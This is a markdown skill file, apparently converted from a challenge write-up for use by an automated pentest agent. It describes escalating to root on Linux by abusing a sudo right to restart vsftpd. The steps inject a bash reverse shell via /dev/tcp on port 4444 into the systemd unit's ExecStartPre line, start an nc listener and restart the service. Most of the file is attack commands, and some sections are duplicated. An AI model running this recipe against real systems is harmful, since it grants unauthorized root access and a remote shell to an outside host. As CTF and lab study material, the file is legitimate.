---
id: challenge-sudo-service-privilege-escalation-e33b7e
name: sudo service privilege escalation
description: If we can execute service command as root, we may be able to escalate to root privilege.
category: pwn
triggers: [sudo service privilege escalation, general, unknown, sudo, service, privilege, escalation]
tools: [netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-849fe6e65533
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo service privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-849fe6e65533.json` (`TECH-0C4E54D992CD1436`)
**Source validation:** `imported`

## When to use

- sudo service privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute service command as root, we may be able to escalate to root privilege.

```bash
sudo -l

(ALL : ALL) /usr/sbin/service vsftpd restart
```

### 2. 1. Find the Location of the Config File

Assume we can operate the vsftpd service as root. Firse off, find the service config file for vsftpd. For instance, we'll find the location as below. When getting the locations, the next thing to do is to check the permission. If we have a write permission for the above each files, we can update the execution when vsftpd started.

```bash
find / -name "*vsftpd*"
```

### 3. 1. Find the Location of the Config File (command 2)

Assume we can operate the vsftpd service as root. Firse off, find the service config file for vsftpd. For instance, we'll find the location as below. When getting the locations, the next thing to do is to check the permission. If we have a write permission for the above each files, we can update the execution when vsftpd started.

```bash
/lib/systemd/system/vsftpd.service
/etc/systemd/system/multi-user.target.wants/vsftpd.service
```

### 4. 2. Update the Config File

Insert the payload for reverse shell to the value of the “ExecStartPre”. Doing this, we can get a shell from our listener when the FTP daemon restarted. Then we need to reload the daemon.

```bash
systemctl daemon-reload
```

**Expected:** [Unit] Description=vsftpd FTP server After=network.target [Service] Type=simple ExecStart=/usr/sbin/vsftpd /etc/vsftpd.conf ExecReload=/bin/kill -HUP $MAINPID ExecStartPre=/bin/bash -c 'bash -i >& /dev/tcp//4444 0>&1' [Install] WantedBy=multi-user.target

### 5. 3. Execution

In local machine, start listener for getting a shell. Now execute the command which can be executed with sudo. We should get a shell as root user.

```bash
nc -lvnp 4444
```

### 6. 3. Execution (command 2)

In local machine, start listener for getting a shell. Now execute the command which can be executed with sudo. We should get a shell as root user.

```bash
sudo /usr/sbin/service vsftpd restart
```

## Placeholders to review

`ALL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
